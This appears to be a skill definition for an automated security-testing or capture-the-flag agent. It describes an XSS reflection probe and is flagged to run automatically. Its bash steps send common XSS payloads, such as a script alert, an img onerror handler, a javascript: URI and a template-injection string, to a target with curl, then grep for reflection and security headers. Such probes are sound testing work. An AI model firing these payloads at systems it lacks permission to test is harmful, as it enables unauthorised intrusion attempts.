---
id: gap-web-xss-probe
name: XSS reflection probe
description: Send common XSS payloads and detect reflection or execution sinks.
category: web
triggers: [xss, cross site scripting, reflection, dom]
tools: [curl, grep]
artifacts: []
requires: [target]
auto: true
trusted: true
priority: 83
network: true
validation: authored
version: 1.0.0
level: technique
depends_on: [web-category-overview, challenge-cross-site-scripting-1-ea9e1c]
references: [skill:web-category-overview, skill:challenge-cross-site-scripting-1-ea9e1c]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: authored
---
# XSS probe

## Steps

### 1. Send payloads

```bash
for p in '<script>alert(1)</script>' '"><img src=x onerror=alert(1)>' 'javascript:alert(1)' '{{constructor.constructor("alert(1)")()}}'; do
  echo "== $p"
  curl -sS --max-time 10 -G --data-urlencode "q=$p" "{target}" 2>/dev/null \
    | grep -aE 'alert\(1\)|onerror|<script|flag\{' | head -5
done
```

### 2. Inspect headers and reflection

```bash
curl -sS -D - --max-time 10 "{target}" -o "{workspace}/xss.html" 2>/dev/null | grep -iE 'content-security|x-frame|set-cookie'
grep -aoE '<script[^>]*>|onerror=|javascript:' "{workspace}/xss.html" 2>/dev/null | head -20
```

## Expected

Unescaped payload reflection, a DOM sink, or a CSP bypass opportunity.
